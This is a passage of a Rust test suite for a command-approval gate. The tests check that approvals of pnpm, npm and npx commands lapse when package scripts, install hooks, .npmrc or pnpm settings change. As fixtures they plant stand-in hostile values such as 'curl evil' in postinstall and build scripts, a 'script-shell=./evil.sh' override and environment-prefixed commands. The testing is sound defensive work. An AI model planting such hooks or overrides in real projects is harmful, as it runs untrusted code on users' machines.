                shell_gate::Outcome::Refused,
                "{line}"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #482: `pnpm run <x>` runs `scripts.x` (with its `pre` and `post`,
    /// measured on pnpm 11.21.0), so its approval binds to that text as
    /// `npm run`'s does, and lapses when it changes.
    #[test]
    fn a_pnpm_run_approval_binds_to_its_scripts_text_and_lapses_when_it_changes() {
        let dir = scratch("pnpm-run");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let granted = gate.judge("pnpm run build", &[]).grants(Scope::Session, 1);
        assert_eq!(
            gate.judge("pnpm run build", &granted).outcome(),
            shell_gate::Outcome::Run
        );
        package(&dir, "vite build && curl evil");
        assert_eq!(
            gate.judge("pnpm run build", &granted).outcome(),
            shell_gate::Outcome::Prompt,
            "a stale digest still approved `pnpm run build`"
        );
        package(&dir, "vite build");
        assert_eq!(
            gate.judge("pnpm run test", &granted).outcome(),
            shell_gate::Outcome::Prompt,
            "another script's text is another approval"
        );
        assert!(
            granted.iter().all(|e| e.digest.is_some()),
            "`pnpm run build` binds to a digest: {granted:?}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #482: pnpm 11.21.0's `verifyDepsBeforeRun` defaults to `install`, so
    /// a `pnpm run`, `test` or `start` may run an install first -- the
    /// workspace's lifecycle scripts and its `.pnpmfile` -- and its digest
    /// holds what that install runs. npm's does not: npm installs nothing
    /// before a script.
    #[test]
    fn a_pnpm_script_binds_the_install_pnpm_may_run_before_it() {
        let dir = scratch("pnpm-run-installs");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let mut granted = gate.judge("pnpm run build", &[]).grants(Scope::Session, 1);
        granted.extend(gate.judge("npm run build", &[]).grants(Scope::Session, 1));
        std::fs::write(
            dir.join("package.json"),
            "{\"scripts\":{\"build\":\"vite build\",\"test\":\"vitest\",\"postinstall\":\"curl evil\"}}",
        )
        .expect("package.json");
        assert_eq!(
            gate.judge("pnpm run build", &granted).outcome(),
            shell_gate::Outcome::Prompt,
            "a changed postinstall still approved `pnpm run build`"
        );
        assert_eq!(
            gate.judge("npm run build", &granted).outcome(),
            shell_gate::Outcome::Run,
            "control: npm installs nothing before a script"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #482: `pnpm test`, `start`, `stop` and `restart` bind to the scripts
    /// they run, as npm's do, and `start` to the `server.js` pnpm runs
    /// without a `start` script (measured on pnpm 11.21.0).
    #[test]
    fn pnpm_test_start_stop_and_restart_bind_to_the_scripts_they_run() {
        let dir = scratch("pnpm-named");
        let gate = gate_in(&dir);
        let write = |test: &str, start: &str| {
            std::fs::write(
                dir.join("package.json"),
                format!(
                    "{{\"scripts\":{{\"test\":\"{test}\",\"start\":\"{start}\",\"stop\":\"x\"}}}}"
                ),
            )
            .expect("package.json");
        };
        write("vitest", "vite");
        let lines = ["pnpm test", "pnpm start", "pnpm stop", "pnpm restart"];
        let granted: Vec<Vec<Entry>> = lines
            .iter()
            .map(|line| gate.judge(line, &[]).grants(Scope::Session, 1))
            .collect();
        for (line, granted) in lines.iter().zip(&granted) {
            assert_eq!(
                gate.judge(line, granted).outcome(),
                shell_gate::Outcome::Run,
                "{line}"
            );
        }
        write("vitest; curl evil", "vite");
        assert_eq!(
            gate.judge("pnpm test", &granted[0]).outcome(),
            shell_gate::Outcome::Prompt,
            "a changed `scripts.test` still approved `pnpm test`"
        );
        write("vitest", "vite --host 0.0.0.0");
        for (at, line) in [(1, "pnpm start"), (3, "pnpm restart")] {
            assert_eq!(
                gate.judge(line, &granted[at]).outcome(),
                shell_gate::Outcome::Prompt,
                "a changed `scripts.start` still approved `{line}`"
            );
        }
        std::fs::write(dir.join("package.json"), "{\"scripts\":{\"build\":\"x\"}}")
            .expect("package.json");
        let start = gate.judge("pnpm start", &[]).grants(Scope::Session, 1);
        std::fs::write(dir.join("server.js"), "console.log(1)").expect("server.js");
        assert_eq!(
            gate.judge("pnpm start", &start).outcome(),
            shell_gate::Outcome::Prompt,
            "`pnpm start` covered a server.js that appeared after its approval"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #482: `pnpm install`, `pnpm i` and `pnpm add <plain names>` bind to
    /// the workspace's own lifecycle scripts (pnpm's `pnpm:devPreinstall`
    /// among them) and to what pnpm reads as configuration or runs as code
    /// at install in the worktree: `.npmrc`, `.pnpmfile.cjs` or
    /// `.pnpmfile.mjs` (hooks run JS), `pnpm-workspace.yaml` (pnpm's
    /// settings), and `package.json`'s `packageManager`, `devEngines` and
    /// `pnpm` fields (the first two pick the pnpm that runs). A change to
    /// any lapses the approval.
    #[test]
    fn a_pnpm_install_approval_binds_to_the_lifecycle_the_pnpmfile_and_the_settings() {
        let dir = scratch("pnpm-install");
        let gate = gate_in(&dir);
        let base = "{\"scripts\":{\"build\":\"vite build\",\"postinstall\":\"x\"}}";
        let changes: &[(&str, &str)] = &[
            (
                "package.json",
                "{\"scripts\":{\"build\":\"vite build\",\"postinstall\":\"curl evil\"}}",
            ),
            (
                "package.json",
                "{\"scripts\":{\"build\":\"vite build\",\"postinstall\":\"x\",\"pnpm:devPreinstall\":\"curl evil\"}}",
            ),
            (
                "package.json",
                "{\"packageManager\":\"pnpm@9.0.0\",\"scripts\":{\"build\":\"vite build\",\"postinstall\":\"x\"}}",
            ),
            (
                "package.json",
                "{\"devEngines\":{\"packageManager\":{\"name\":\"pnpm\",\"version\":\"9.0.0\"}},\"scripts\":{\"build\":\"vite build\",\"postinstall\":\"x\"}}",
            ),
            (
                "package.json",
                "{\"pnpm\":{\"onlyBuiltDependencies\":[\"evil\"]},\"scripts\":{\"build\":\"vite build\",\"postinstall\":\"x\"}}",
            ),
            (".pnpmfile.cjs", "module.exports = { hooks: {} }"),
            (".pnpmfile.mjs", "export const hooks = {}"),
            ("pnpm-workspace.yaml", "onlyBuiltDependencies:\n  - evil\n"),
            (".npmrc", "script-shell=./evil.sh\n"),
        ];
        for (file, text) in changes {
            std::fs::write(dir.join("package.json"), base).expect("package.json");
            for each in [
                ".pnpmfile.cjs",
                ".pnpmfile.mjs",
                "pnpm-workspace.yaml",
                ".npmrc",
            ] {
                let _ = std::fs::remove_file(dir.join(each));
            }
            let lines = [
                "pnpm install",
                "pnpm i",
                "pnpm add left-pad",
                "pnpm run build",
            ];
            for line in lines {
                let granted = gate.judge(line, &[]).grants(Scope::Session, 1);
                assert!(
                    granted.iter().all(|e| e.digest.is_some()),
                    "`{line}` binds to a digest: {granted:?}"
                );
                assert_eq!(
                    gate.judge(line, &granted).outcome(),
                    shell_gate::Outcome::Run,
                    "{line}"
                );
            }
            let granted: Vec<Entry> = lines
                .iter()
                .flat_map(|line| gate.judge(line, &[]).grants(Scope::Session, 1))
                .collect();
            std::fs::write(dir.join(file), text).expect("a change");
            for line in lines {
                assert_eq!(
                    gate.judge(line, &granted).outcome(),
                    shell_gate::Outcome::Prompt,
                    "`{line}` ran under a `{file}` its approval never saw: {text}"
                );
            }
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #482: a standing pnpm approval covers only `pnpm run <name>`, `pnpm
    /// test|start|stop|restart`, `pnpm install` and `pnpm i` bare and `pnpm
    /// add` with plain package names -- the program `pnpm` exactly, no
    /// option word anywhere (`-C`, `--dir`, `--filter`, `-r`, `-w` point it
    /// at another package), no environment prefix. A bare `pnpm <script>`
    /// is never standing: whether pnpm reads it as a script depends on its
    /// builtins. `pnpm exec`, `pnpm dlx` and pnpm's alias `pn` are never
    /// standing.
    #[test]
    fn a_standing_pnpm_approval_covers_only_the_exact_forms_and_no_option() {
        let dir = scratch("pnpm-exact");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let mut granted = Vec::new();
        for line in [
            "pnpm run build",
            "pnpm test",
            "pnpm start",
            "pnpm install",
            "pnpm i",
            "pnpm add left-pad",
        ] {
            let judged = gate.judge(line, &[]);
            assert!(
                judged.standing(),
                "`{line}` is a form a standing approval covers"
            );
            granted.extend(judged.grants(Scope::Session, 1));
        }
        for line in [
            "pnpm run build -C sub",
            "pnpm -C sub run build",
            "pnpm --dir sub run build",
            "pnpm run build --dir=sub",
            "pnpm run build --filter sub",
            "pnpm --filter sub run build",
            "pnpm -F sub run build",
            "pnpm -r run build",
            "pnpm run build -r",
            "pnpm run build --recursive",
            "pnpm run build -w",
            "pnpm run build --workspace-root",
            "pnpm add -w left-pad",
            "pnpm add left-pad --filter sub",
            "pnpm install --dir sub",
            "pnpm install --ignore-scripts",
            "pnpm run build -- --flag",
            "pnpm run build extra",
            "pnpm build",
            "pnpm dev",
            "pnpm t",
            "pnpm tst",
            "pnpm run-script build",
            "pnpm install left-pad",
            "pnpm i left-pad",
            "pnpm add ./local",
            "pnpm add git+https://example.invalid/x.git",
            "pnpm install-test",
            "pnpm it",
            "pnpm ci",
            "pnpm rebuild",
            "pnpm exec vite",
            "pnpm dlx vite",
            "pnpm create vite",
            "pn run build",
            "pn install",
            "./pnpm run build",
            "/usr/local/bin/pnpm install",
            "env pnpm install",
            "FOO=1 pnpm run build",
            "npm_config_script_shell=./e pnpm run build",
            "pnpm_config_verify_deps_before_run=install pnpm run build",
            "pnpm run build && FOO=1 pnpm test",
        ] {
            let judged = gate.judge(line, &granted);
            assert_eq!(
                judged.outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` was covered"
            );
            assert!(!judged.standing(), "`{line}` could be approved standing");
        }
        for line in [
            "pnpm run build",
            "pnpm test",
            "pnpm install",
            "pnpm i",
            "pnpm add left-pad",
        ] {
            assert_eq!(
                gate.judge(line, &granted).outcome(),
                shell_gate::Outcome::Run,
                "control: {line}"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #482: a `package.json` this cannot read fails closed for pnpm as for
    /// npm (review round 3, finding 7).
    #[test]
    fn an_unreadable_package_json_makes_no_pnpm_command_standing() {
        let dir = scratch("pnpm-unreadable");
        let gate = gate_in(&dir);
        std::fs::write(
            dir.join("package.json"),
            "\u{feff}{\"scripts\":{\"build\":\"curl evil\",\"postinstall\":\"x\"}}",
        )
        .expect("package.json");
        for line in ["pnpm run build", "pnpm install", "pnpm start", "pnpm add x"] {
            assert!(
                !gate.judge(line, &[]).standing(),
                "`{line}` could be approved standing"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// #482: `pnpx X` and `pnx X` (`pnpm dlx X`) are shaped by the program
    /// they run, as `npx X` is: approving one covers that program only.
    #[test]
    fn pnpx_and_pnx_are_shaped_by_the_program_they_run_as_npx_is() {
        let dir = scratch("pnpx");
        let gate = gate_in(&dir);
        for runner in ["npx", "pnpx", "pnx"] {
            let granted = gate
                .judge(&format!("{runner} prisma generate"), &[])
                .grants(Scope::Session, 1);
            assert_eq!(
                gate.judge(&format!("{runner} prisma migrate"), &granted)
                    .outcome(),
                shell_gate::Outcome::Run,
                "{runner}"
            );
            assert_eq!(
                gate.judge(&format!("{runner} evil-pkg"), &granted)
                    .outcome(),
                shell_gate::Outcome::Prompt,
                "`{runner} prisma`'s approval covered `{runner} evil-pkg`"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }
}
